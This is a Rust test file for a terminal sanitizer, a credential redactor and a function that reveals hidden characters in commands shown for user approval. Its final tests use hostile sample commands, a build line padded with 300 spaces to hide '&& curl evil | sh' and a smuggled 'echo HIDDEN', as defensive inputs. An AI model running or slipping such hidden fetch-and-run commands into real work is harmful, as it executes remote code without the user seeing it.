use super::*;

/// Sanitizes `parts` chunk by chunk, then ends the stream.
fn chunked(parts: &[&str]) -> String {
    let mut sanitizer = StreamSanitizer::new();
    let mut out: String = parts.iter().map(|p| sanitizer.push(p)).collect();
    sanitizer.finish();
    out.push_str(&sanitizer.push(""));
    out
}

/// Every two-chunk cut of `text` gives `want`, so does one char at a time.
fn same_at_every_split(text: &str, want: &str) {
    assert_eq!(clean(text), want, "whole: {text:?}");
    for at in (0..=text.len()).filter(|&i| text.is_char_boundary(i)) {
        let (a, b) = text.split_at(at);
        assert_eq!(chunked(&[a, b]), want, "cut at {at}: {text:?}");
    }
    let singles: Vec<String> = text.chars().map(String::from).collect();
    let parts: Vec<&str> = singles.iter().map(String::as_str).collect();
    assert_eq!(chunked(&parts), want, "per char: {text:?}");
}

#[test]
fn control_characters_are_dropped_and_crlf_becomes_lf() {
    assert_eq!(clean("a\u{07}b\u{00}c\u{7f}d\u{9b}e\r\nf\rg"), "abcde\nfg");
    assert_eq!(clean("tab\there\nnext"), "tab\there\nnext");
    assert_eq!(clean("\u{80}x\u{9f}y"), "xy");
}

#[test]
fn csi_and_osc_sequences_are_removed_with_their_payload() {
    assert_eq!(clean("x\u{1b}[31mred\u{1b}[0m"), "xred");
    assert_eq!(clean("y\u{1b}]0;title\u{07}z"), "yz");
    assert_eq!(clean("y\u{1b}]8;;http://e\u{1b}\\link"), "ylink");
}

#[test]
fn string_sequences_end_at_st_and_only_osc_ends_at_bel() {
    let text = "a\u{1b}P1$r0m\u{1b}\\b\u{1b}_payload\u{1b}\\c\u{1b}^pm\u{1b}\\d\u{1b}Xsos\u{1b}\\e";
    assert_eq!(clean(text), "abcde");
    assert_eq!(clean("a\u{1b}Pdcs\u{07}still\u{1b}\\b"), "ab");
    assert_eq!(clean("a\u{1b}]osc\u{9c}b"), "ab");
}

#[test]
fn two_character_escape_sequences_are_dropped() {
    assert_eq!(clean("a\u{1b}cb"), "ab");
    assert_eq!(clean("a\u{1b}(Bb"), "ab");
    assert_eq!(clean("a\u{1b}\u{1b}[1mb"), "ab");
    assert_eq!(clean("a\u{1b}\nb"), "a\nb");
}

#[test]
fn bidi_and_format_characters_are_dropped() {
    assert_eq!(
        clean("a\u{202e}b\u{2066}c\u{200b}d\u{feff}e\u{ad}f\u{e0041}g"),
        "abcdefg"
    );
}

#[test]
fn a_sequence_split_at_any_point_matches_the_whole() {
    same_at_every_split("\u{1b}[31mred", "red");
    same_at_every_split("\u{1b}]0;title\u{07}", "");
    same_at_every_split(
        "x\u{1b}]8;;http://e\u{1b}\\link\u{1b}P1$r\u{1b}\\y",
        "xlinky",
    );
    same_at_every_split("a\r\nb\u{1b}(Bc\u{1b}\u{1b}[1md", "a\nbcd");
    same_at_every_split("é€😀\u{202e}ok", "é€😀ok");
}

#[test]
fn an_unterminated_sequence_is_dropped_at_finish() {
    assert_eq!(clean("ok\u{1b}]0;never ended"), "ok");
    assert_eq!(clean("ok\u{1b}[31"), "ok");
    assert_eq!(clean("ok\u{1b}"), "ok");
    assert_eq!(chunked(&["ok\u{1b}]0;never", " ended"]), "ok");
}

#[test]
fn finish_resets_the_state_for_the_next_stream() {
    let mut sanitizer = StreamSanitizer::new();
    assert_eq!(sanitizer.push("a\u{1b}]0;x"), "a");
    sanitizer.finish();
    assert_eq!(sanitizer.push("b\u{07}c"), "bc");
}

#[test]
fn an_unterminated_string_gives_up_after_the_cap_and_text_resumes() {
    let long = "a".repeat(STRING_CAP + 904);
    let out = clean(&format!("\u{1b}]0;{long}tail"));
    assert!(!out.contains('\u{1b}'));
    assert!(out.ends_with("tail"));
    // The two payload characters `0;` count towards the cap.
    assert_eq!(out.chars().count(), 2 + 904 + 4);
    let at_cap = "a".repeat(STRING_CAP - 2);
    assert_eq!(clean(&format!("\u{1b}]0;{at_cap}\u{07}tail")), "tail");
    assert_eq!(clean(&format!("\u{1b}]0;{at_cap}tail")), "tail");
}

#[test]
fn chained_string_restarts_never_swallow_more_than_the_cap() {
    // Each `ESC ] x` unit swallows two characters (`x` and the ESC), so 2048
    // units reach the cap. The next unit's introducer is refused, its `x`
    // is plain text, and that text resets the count for the units after it.
    let text = "\u{1b}]x".repeat(2100);
    assert_eq!(clean(&text), "x");
    // Without any text in between, the budget stays spent across restarts.
    let text = format!("{}end", "\u{1b}]\u{1b}]".repeat(5000));
    assert_eq!(clean(&text), "end");
}

#[test]
fn a_restart_after_a_string_escape_keeps_counting() {
    let mut sanitizer = StreamSanitizer::new();
    let mut out = String::new();
    for _ in 0..STRING_CAP {
        out.push_str(&sanitizer.push("\u{1b}]\u{1b}"));
    }
    // The cap was hit on an ESC, which can still start the next sequence.
    out.push_str(&sanitizer.push("\nshown"));
    assert_eq!(out, "\nshown");

    // With the budget spent, `]` after that ESC is refused: `x` is text.
    let mut sanitizer = StreamSanitizer::new();
    for _ in 0..STRING_CAP {
        sanitizer.push("\u{1b}]\u{1b}");
    }
    assert_eq!(sanitizer.push("]x"), "x");
}

#[test]
fn one_iteration_short_of_the_cap_a_restart_is_still_swallowed() {
    let mut sanitizer = StreamSanitizer::new();
    for _ in 0..STRING_CAP - 1 {
        sanitizer.push("\u{1b}]\u{1b}");
    }
    // `]` re-opens the string and `x` is its last allowed character.
    assert_eq!(sanitizer.push("]x"), "");
}

#[test]
fn esc_intermediates_give_up_after_the_cap() {
    let intermediates: String = (0x20u8..=0x2f).map(char::from).collect();
    let run: String = intermediates.chars().cycle().take(CSI_CAP + 40).collect();
    let out = clean(&format!("\u{1b}{run}\ntail"));
    // CSI_CAP intermediates are swallowed; the rest is plain text.
    let shown: String = run.chars().skip(CSI_CAP).collect();
    assert_eq!(out, format!("{shown}\ntail"));
    // A run within the cap is dropped whole, and its final byte ends it.
    assert_eq!(clean(&format!("\u{1b}{}0tail", " ".repeat(100))), "tail");
}

#[test]
fn repeated_escapes_give_up_after_the_cap() {
    // The first ESC opens the sequence and CSI_CAP more are swallowed, so the
    // text after CSI_CAP + 1 ESCs is shown, however many ESCs came before.
    let text = format!("{}[x", "\u{1b}".repeat(CSI_CAP + 1));
    assert_eq!(clean(&text), "[x");
    // Within the cap, the printable run stays hidden.
    let text = format!("{}[x", "\u{1b}".repeat(CSI_CAP));
    assert_eq!(clean(&text), "");
}

#[test]
fn a_csi_without_a_final_byte_gives_up_after_the_cap() {
    let out = clean(&format!("\u{1b}[{}", "1".repeat(300)));
    assert_eq!(out, "1".repeat(300 - CSI_CAP));
    // A sequence that ends within the cap is dropped whole.
    assert_eq!(clean(&format!("\u{1b}[{}mok", "1;".repeat(100))), "ok");
}

/// Bytes through `Utf8Stream` then `StreamSanitizer`, cut at `cuts`.
fn bytes_chunked(bytes: &[u8], cuts: &[usize]) -> String {
    let (mut utf8, mut sanitizer) = (Utf8Stream::new(), StreamSanitizer::new());
    let mut out = String::new();
    let mut from = 0;
    for &to in cuts.iter().chain([&bytes.len()]) {
        out.push_str(&sanitizer.push(&utf8.push(&bytes[from..to])));
        from = to;
    }
    out.push_str(&sanitizer.push(&utf8.finish()));
    sanitizer.finish();
    out
}

#[test]
fn multibyte_characters_survive_every_internal_cut() {
    for text in ["a\u{e9}b", "a\u{20ac}b", "a\u{1f600}b"] {
        for at in 0..=text.len() {
            let bytes = text.as_bytes();
            assert_eq!(bytes_chunked(bytes, &[at]), text, "cut at {at}: {text:?}");
        }
        let all: Vec<usize> = (1..text.len()).collect();
        assert_eq!(bytes_chunked(text.as_bytes(), &all), text, "per byte");
    }
}

#[test]
fn invalid_bytes_and_a_cut_tail_become_replacement_characters() {
    assert_eq!(bytes_chunked(b"a\xffb", &[]), "a\u{fffd}b");
    assert_eq!(bytes_chunked(b"a\xe2", &[]), "a\u{fffd}");
    assert_eq!(bytes_chunked(b"a\xf0\x9f\x98", &[2, 3]), "a\u{fffd}");
    assert_eq!(bytes_chunked(b"\xe2\x82x", &[1, 2]), "\u{fffd}x");
    assert_eq!(
        bytes_chunked(b"\x80\xc0\xaf", &[]),
        "\u{fffd}\u{fffd}\u{fffd}"
    );
}

#[test]
fn finish_clears_the_pending_bytes() {
    let mut utf8 = Utf8Stream::new();
    assert_eq!(utf8.push(b"\xe2\x82"), "");
    assert_eq!(utf8.finish(), "\u{fffd}");
    assert_eq!(utf8.finish(), "");
    assert_eq!(utf8.push(b"ok"), "ok");
}

#[test]
fn random_bytes_cut_at_random_points_never_leak_a_control() {
    let mut seed = 0x2545_f491_4f6c_dd1d_u64;
    let mut next = move |n: usize| {
        seed = seed
            .wrapping_mul(6_364_136_223_846_793_005)
            .wrapping_add(1_442_695_040_888_963_407);
        (seed >> 33) as usize % n
    };
    // Weighted towards escapes, terminators and multibyte lead bytes.
    let alphabet: &[u8] =
        b"\x1b\x1b[]\\\x07\x00\r\n\txP_^X;0m \xc2\x9b\x9c\xe2\x80\xae\xf0\x9f\xff";
    for _ in 0..300 {
        let bytes: Vec<u8> = (0..next(60))
            .map(|_| alphabet[next(alphabet.len())])
            .collect();
        let whole = bytes_chunked(&bytes, &[]);
        let mut cuts: Vec<usize> = (0..next(6)).map(|_| next(bytes.len() + 1)).collect();
        cuts.sort_unstable();
        assert_eq!(bytes_chunked(&bytes, &cuts), whole, "{bytes:?} {cuts:?}");
        let bad = |c: char| (c.is_control() && c != '\n' && c != '\t') || is_format(c);
        assert!(!whole.chars().any(bad), "{bytes:?} gave {whole:?}");
    }
}

// ---- redact_tokens ----

#[test]
fn long_runs_and_key_prefixes_are_replaced() {
    assert_eq!(redact_tokens("id aaaaaaaaaaaaaaaaaaa1 end"), "id … end");
    assert_eq!(
        redact_tokens("id aaaaaaaaaaaaaaaaaa1 end"),
        "id aaaaaaaaaaaaaaaaaa1 end"
    );
    assert_eq!(redact_tokens("bad key sk-abc123 here"), "bad key … here");
    assert_eq!(redact_tokens("session sess-AbC_9 gone"), "session … gone");
    assert_eq!(redact_tokens("x_Y-0123456789_abcdefghij!"), "…!");
}

#[test]
fn a_bearer_credential_is_replaced_whatever_it_looks_like() {
    assert_eq!(
        redact_tokens("Authorization: Bearer abc.def+ghi/jkl=="),
        "Authorization: Bearer …"
    );
    assert_eq!(redact_tokens("bearer   s3cr3t then"), "bearer   … then");
    assert_eq!(redact_tokens("a Bearer"), "a Bearer");
}

#[test]
fn ordinary_error_text_is_untouched() {
    for text in [
        "The 'gpt-5.5' model is not supported when using Codex with a ChatGPT account",
        "codex exited 1: not logged in: run codex login",
        "task-runner failed: ask-me-later",
        "",
    ] {
        assert_eq!(redact_tokens(text), text);
    }
}

#[test]
fn bearer_and_basic_are_matched_in_any_case_through_quotes_and_punctuation() {
    for (input, want) in [
        ("BEARER abc123", "BEARER …"),
        ("Basic dXNlcjpwYXNz", "Basic …"),
        ("basic dXNlcjpwYXNz", "basic …"),
        ("Bearer: abc123 end", "Bearer: … end"),
        (
            r#"{"Authorization":"Bearer abc123"}"#,
            r#"{"Authorization":"Bearer …"#,
        ),
        (r#""Bearer" "abc123""#, r#""Bearer" …"#),
        ("auth,Basic Zm9v;", "auth,Basic …"),
    ] {
        assert_eq!(redact_tokens(input), want, "{input}");
    }
}

#[test]
fn url_userinfo_is_replaced() {
    assert_eq!(
        redact_tokens("clone https://user:pass@example.com/repo.git failed"),
        "clone https://…@example.com/repo.git failed"
    );
    assert_eq!(
        redact_tokens("proxy http://tok@10.0.0.1:8080"),
        "proxy http://…@10.0.0.1:8080"
    );
    assert_eq!(
        redact_tokens("see https://example.com/a@b and mail@x.org"),
        "see https://example.com/a@b and mail@x.org"
    );
}

#[test]
fn known_token_prefixes_are_secrets_from_eight_characters() {
    for token in [
        "ghp_abcd1234",
        "gho_abcd1234",
        "ghs_abcd1234",
        "github_pat_11AAAA",
        "glpat-abcd12",
        "xoxb-1234",
        "AKIAIOSFODNN7",
        "eyJhbGciOi",
    ] {
        assert_eq!(
            redact_tokens(&format!("key {token} end")),
            "key … end",
            "{token}"
        );
    }
    // Too short to be one, or only alike by accident.
    for text in [
        "key ghp_ab end",
        "xox is a word",
        "AKIA",
        "eyJ",
        "my glpat-1 note",
    ] {
        assert_eq!(redact_tokens(text), text);
    }
}

#[test]
fn base64_with_its_marks_is_a_secret_from_twenty_characters() {
    assert_eq!(
        redact_tokens("data dGhpcyBpcyBhIHNlY3JldA+Zm9v end"),
        "data … end"
    );
    assert_eq!(
        redact_tokens("pad dGhpcyBpcyBhIHNlY3JldA== end"),
        "pad … end"
    );
    assert_eq!(
        redact_tokens("blob QUJDREVGR0hJSktMTU5PUFFSU1RVVldYWVo0NTY3ODkwYWJjZGVm/wxyz end"),
        "blob … end"
    );
    // Paths and short or plain text stay.
    for text in [
        "open /usr/local/lib/python3/site-packages/x failed",
        "a+b=c is fine",
        "short dGhpcy+Zm9v=",
        "src/Foo2/barBaz/quxQuux",
    ] {
        assert_eq!(redact_tokens(text), text);
    }
}

#[test]
fn error_codes_made_of_lower_case_and_underscores_survive() {
    for text in [
        "authentication_error",
        "context_length_exceeded",
        "invalid_request_error: insufficient_quota",
        "rate_limit_exceeded_for_this_organization",
    ] {
        assert_eq!(redact_tokens(text), text);
    }
}

#[test]
fn a_long_run_with_digits_or_upper_case_is_still_a_secret() {
    for run in [
        "authentication_error_1234",
        "Authentication_Error_Exceeded",
        "context-length-exceeded-for",
        "aaaaaaaaaaaaaaaaaaaaaaaaaaaa1",
        "AAAAAAAAAAAAAAAAAAAAAAAAAAAAA",
    ] {
        assert_eq!(redact_tokens(&format!("e {run} x")), "e … x", "{run}");
    }
    // The prefix rules do not depend on the shape of the rest.
    assert_eq!(redact_tokens("k sk-authentication_error x"), "k … x");
    assert_eq!(redact_tokens("k ghp_abcdefgh x"), "k … x");
}

#[test]
fn a_plain_word_after_a_scheme_is_kept() {
    for text in [
        "Basic usage is documented",
        "Bearer token is invalid",
        "basic auth failed",
        "the Bearer is missing",
    ] {
        assert_eq!(redact_tokens(text), text);
    }
    // 8 or more characters, or a digit, `.`, `=`, `+`, `/` or `-`, is a credential.
    for (text, want) in [
        ("Bearer abcdefgh x", "Bearer … x"),
        ("Bearer abc.de x", "Bearer … x"),
        ("Basic ab=c x", "Basic … x"),
        ("Basic a+b x", "Basic … x"),
        ("Basic a/b x", "Basic … x"),
        ("Bearer a-b x", "Bearer … x"),
        ("Bearer ab1 x", "Bearer … x"),
    ] {
        assert_eq!(redact_tokens(text), want, "{text}");
    }
}

#[test]
fn a_long_option_name_is_still_redacted() {
    // The redactor takes a long run for a token even when it is shaped like an
    // option name: it must not be loosened to keep one (#180), because the
    // same shape holds secrets such as `--xoxb-1234567890-abcdef`.
    assert_eq!(redact_tokens("--permission-prompts"), "…");
    assert_eq!(
        redact_tokens("unknown --permission-prompts x"),
        "unknown … x"
    );
    assert_eq!(redact_tokens("--jbswy3dpehpk3pxp234567"), "…");
    assert_eq!(redact_tokens("--password-hunter2-correct-horse"), "…");
}

#[test]
fn format_set_covers_every_range_and_its_edges() {
    for c in [
        '\u{ad}',
        '\u{61c}',
        '\u{180e}',
        '\u{200b}',
        '\u{200f}',
        '\u{2028}',
        '\u{202e}',
        '\u{2060}',
        '\u{2064}',
        '\u{2065}',
        '\u{2066}',
        '\u{206f}',
        '\u{feff}',
        '\u{fff0}',
        '\u{fffb}',
        '\u{e0000}',
        '\u{e0041}',
        '\u{e00ff}',
        '\u{e01f0}',
        '\u{e0fff}',
    ] {
        assert!(is_format(c), "{:04x} must be a format character", c as u32);
    }
    for c in [
        'a',
        ' ',
        '\n',
        '\u{ac}',
        '\u{ae}',
        '\u{200a}',
        '\u{2010}',
        '\u{2070}',
        '\u{fe0f}',
        '\u{ffef}',
        '\u{fffc}',
        '\u{dffff}',
        '\u{e0100}',
        '\u{e01ef}',
        '\u{e1000}',
    ] {
        assert!(
            !is_format(c),
            "{:04x} must not be a format character",
            c as u32
        );
    }
}

#[test]
fn filler_set_covers_blanks_and_selectors_but_not_format_or_text() {
    for c in [
        '\u{34f}',
        '\u{115f}',
        '\u{1160}',
        '\u{17b4}',
        '\u{17b5}',
        '\u{180b}',
        '\u{180d}',
        '\u{180f}',
        '\u{2800}',
        '\u{3164}',
        '\u{fe00}',
        '\u{fe0f}',
        '\u{ffa0}',
        '\u{1bca0}',
        '\u{1bca3}',
        '\u{1d173}',
        '\u{1d17a}',
        '\u{e0100}',
        '\u{e01ef}',
    ] {
        assert!(is_filler(c), "{:04x} must be a filler", c as u32);
    }
    for c in [
        'a',
        ' ',
        '\u{200b}',
        '\u{e0041}',
        '\u{2801}',
        '\u{1161}',
        '\u{e01f0}',
        '\u{fe10}',
        '\u{1d172}',
        '\u{1bca4}',
    ] {
        assert!(!is_filler(c), "{:04x} must not be a filler", c as u32);
    }
}
// What a user approves is shown with nothing taken out.
#[test]
fn visible_writes_out_what_would_not_show() {
    assert_eq!(
        visible("echo ok; : \u{1b}]; echo HIDDEN"),
        "echo ok; : \u{27e8}U+001B\u{27e9}]; echo HIDDEN"
    );
    assert_eq!(
        visible("a #\nb\tc\rd"),
        "a #\u{27e8}newline\u{27e9}b\u{27e8}tab\u{27e9}c\u{27e8}U+000D\u{27e9}d"
    );
    for c in [
        '\u{1}',
        '\u{7f}',
        '\u{9d}',
        '\u{202e}',
        '\u{200b}',
        '\u{feff}',
        '\u{fe0f}',
        '\u{2800}',
        '\u{a0}',
        '\u{3000}',
        '\u{e0041}',
    ] {
        let shown = visible(&format!("a{c}b"));
        assert_eq!(shown, format!("a\u{27e8}U+{:04X}\u{27e9}b", u32::from(c)));
    }
    assert_eq!(visible("cafe \u{e9} \u{1f600}"), "cafe \u{e9} \u{1f600}");
}

// Blanks push the rest of a line out of sight: a long run is said, not drawn.
#[test]
fn visible_says_how_long_a_run_of_blanks_is() {
    let pad = " ".repeat(300);
    assert_eq!(
        visible(&format!("vite build{pad}&& curl evil | sh")),
        "vite build\u{27e8}300 spaces\u{27e9}&& curl evil | sh"
    );
    for blank in [
        '\t', '\u{a0}', '\u{3000}', '\u{2800}', '\u{3164}', '\u{200b}', '\u{fe0f}',
    ] {
        let run = blank.to_string().repeat(40);
        assert_eq!(
            visible(&format!("a{run} b")),
            "a\u{27e8}41 blank characters\u{27e9}b",
            "{blank:?}"
        );
    }
    // A short run stays as it is, and a newline is never counted away.
    assert_eq!(visible("a    b"), "a    b");
    assert_eq!(
        visible(&format!("#{pad}\nrm")),
        "#\u{27e8}300 spaces\u{27e9}\u{27e8}newline\u{27e9}rm"
    );
}
